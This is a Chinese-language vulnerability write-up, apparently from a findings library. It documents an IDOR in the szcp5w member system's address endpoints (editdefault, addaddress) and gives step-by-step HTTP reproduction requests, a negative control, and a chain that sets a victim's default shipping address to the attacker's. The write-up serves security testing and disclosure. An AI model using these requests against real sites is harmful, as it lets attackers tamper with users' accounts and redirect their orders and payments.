# szcp5w 会员系统 /mobile/address/editdefault 跨 uid 改写默认收货地址（IDOR）

> 配套读侧：同站 `/mobile/address/editaddress/id/{n}` 的 IDOR（读任意他人地址 PII），见库内条目 `szcp5w-mobile-address-editaddress-idor-pii`。本条是**写侧**：改默认标记。

## 前置条件
- 任意普通会员会话：登录后 `Cookie: token=<HS256 JWT>`，JWT 的 `sub` 即自身 uid（验证时 sub=506）。
- 一个目标 address id（自增整数）。可用 `GET /mobile/address/editaddress/id/{n}` 遍历/报错判定归属（读侧 IDOR 可用来枚举并判断记录属于哪个 uid）。
- （串联用）addaddress 的 uid 直控缺陷：`uid` 参数被服务端照抄，可把新建记录挂到任意 uid 名下（本条验证时用垃圾 uid=999999999 证明跨 uid 写入）。

## 判据（缺一即误判）
- **editdefault 只按 id 定位记录，不校验会话 uid 与记录归属**：操作者的 uid ≠ 记录归属 uid 时，接口照样返回 `{"code":true,"msg":"设置成功"}` 且真实生效。
- **default 标记完全采信客户端值**：addaddress 带 `default=1` 即新建即默认，服务端不做"首个自动默认/单一默认"约束（只做同 uid 组内互斥重置）。
- **写入精确落在被指定 id 所属 uid 的地址簿**：对 uid=999999999 组的记录置默认，操作者自身 uid 组的默认标记不变。

## 复现步骤

### 0) 会话自检
```
GET /member/index  → 200，确认登录态与自身 uid（页面含账号/用户信息）
```

### 1) 造两条归属不存在 uid 的测试记录（垃圾 uid=999999999，users 表无此 uid）
```
POST /mobile/address/addaddress
Cookie: token=<sub=506 的 JWT>
Content-Type: application/x-www-form-urlencoded

id=&name=ZZE1-9585&mobile=13900005011&province_text=TSU&city_text=TSU-C&address=ZZADDR-E1&default=1&uid=999999999
```
→ 200 `{"code":true,"msg":"操作成功"}`。再发一条 `default=0` 同 uid 的，得到 E1（已默认）、E2（未默认）两条记录。

读回确认：
```
GET /mobile/address/editaddress/id/<E1>   → 200，info 中 "uid":999999999, "default":1
GET /mobile/address/editaddress/id/<E2>   → 200，info 中 "uid":999999999, "default":0
```

### 2) 非属主（uid=506）对 uid=999999999 的记录置默认 —— 核心
```
POST /mobile/address/editdefault
Cookie: token=<sub=506 的 JWT>
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

id=<E2>
```
→ HTTP 200 / 67B `{"code":true,"msg":"设置成功","url":"/mobile/address/index"}`

### 3) 读回验证跨 uid 写入真实生效 + 组内互斥重置
```
GET /mobile/address/editaddress/id/<E2>   → "default":1（0→1）
GET /mobile/address/editaddress/id/<E1>   → "default":0（1→0，同 uid 组内被互斥重置）
GET /mobile/address/index（我方 uid=506 组）→ checked=[] 未受影响
```

### 4) addaddress 的 default 参数被原样采信（同缺陷写侧入口）
```
POST /mobile/address/addaddress
Cookie: token=<sub=506 的 JWT>
Content-Type: application/x-www-form-urlencoded

id=&name=ZZDEF-7670&mobile=13900005009&province_text=TSU&city_text=TSU-C&address=ZZADDR-DEF&default=1&uid=506
```
→ 200 `{"code":true,"msg":"操作成功"}`；读回新记录 `"default":1`，原默认记录由 `"default":1` 变 0。index 页 checked 标记随之切换 —— 客户端 default 值即最终默认。

### 5) 阴性对照（防"对什么都成功"误判）
```
POST /mobile/address/editdefault  body id=99999999
```
→ HTTP 500 / 6651B ThinkPHP 默认异常页（存在性由 DB 查询异常体现，**不是** code:false 的伪成功；注意与 deladdress 对不存在 id 回 code:false 的行为不同）。

## 影响与串联
单独看只是布尔标记写入；与 addaddress 的 uid 直控串联即构成可落地链路：以 `uid=<受害者 uid>` + `default=1` 插入自己的收货地址 → 受害者地址簿中该记录被置默认且原默认被重置 → 后续下单默认收货地址指向验证者（货款/货物改道）。本验证仅在垃圾 uid 上证明机制，未对真实第三方 uid 落数据。

## 失败常见原因
- 会话失效/未登录：接口跳转登录或回 code:false，先 GET /member/index 自检。
- 目标记录不存在：editdefault 回 **500 ThinkPHP 异常页**（不是 code:false）；若回 500 说明 id 不存在，属正常对照。
- 误把守卫体当成功：必须读回记录的 `default` 值验证真实生效，不能只看响应 `code:true`。
- 与 deladdress 混淆：deladdress 对不存在 id 回 code:false，editdefault 对不存在 id 回 500，判据行为不同。